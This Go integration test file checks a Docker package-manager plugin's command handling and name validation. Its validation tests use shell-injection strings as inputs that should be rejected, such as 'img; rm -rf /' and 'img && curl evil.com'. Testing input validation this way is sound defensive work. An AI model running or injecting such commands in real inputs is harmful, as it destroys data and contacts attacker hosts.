//go:build integration

package main_test

import (
	"context"
	"os"

	. "github.com/onsi/ginkgo/v2"
	. "github.com/onsi/gomega"

	main "github.com/jameswlane/devex/packages/package-manager-docker"
	sdk "github.com/jameswlane/devex/packages/plugin-sdk"
	"github.com/jameswlane/devex/packages/plugin-sdk/sdktest"
)

var _ = Describe("Docker Package Manager Integration Tests", Label("integration"), func() {
	var (
		plugin *main.DockerInstaller
		tmpDir string
	)

	BeforeEach(func() {
		var err error
		tmpDir, err = os.MkdirTemp("", "docker-integration-test-")
		Expect(err).NotTo(HaveOccurred())
		plugin = main.NewDockerPlugin()
	})

	AfterEach(func() {
		if tmpDir != "" {
			_ = os.RemoveAll(tmpDir)
		}
	})

	Describe("Validation and Unknown Commands", func() {
		It("rejects unknown commands", func() {
			_, err := sdktest.RunProvider(context.Background(), plugin, sdktest.NewRequest("unknown-command").Build())
			Expect(err).To(MatchError(ContainSubstring("unknown command")))
		})

		It("validates image names on pull", func() {
			for _, bad := range []string{"img; rm -rf /", "img && curl evil.com", ""} {
				_, err := sdktest.RunProvider(context.Background(), plugin, dockerPkgReq("pull", bad))
				Expect(err).To(MatchError(MatchRegexp("invalid|cannot be empty")))
			}
		})

		It("validates container names on uninstall", func() {
			for _, bad := range []string{"c; rm -rf /", "c && curl evil.com", ""} {
				_, err := sdktest.RunProvider(context.Background(), plugin, dockerPkgReq(sdk.CommandUninstall, bad))
				Expect(err).To(MatchError(MatchRegexp("invalid|cannot be empty")))
			}
		})
	})
})
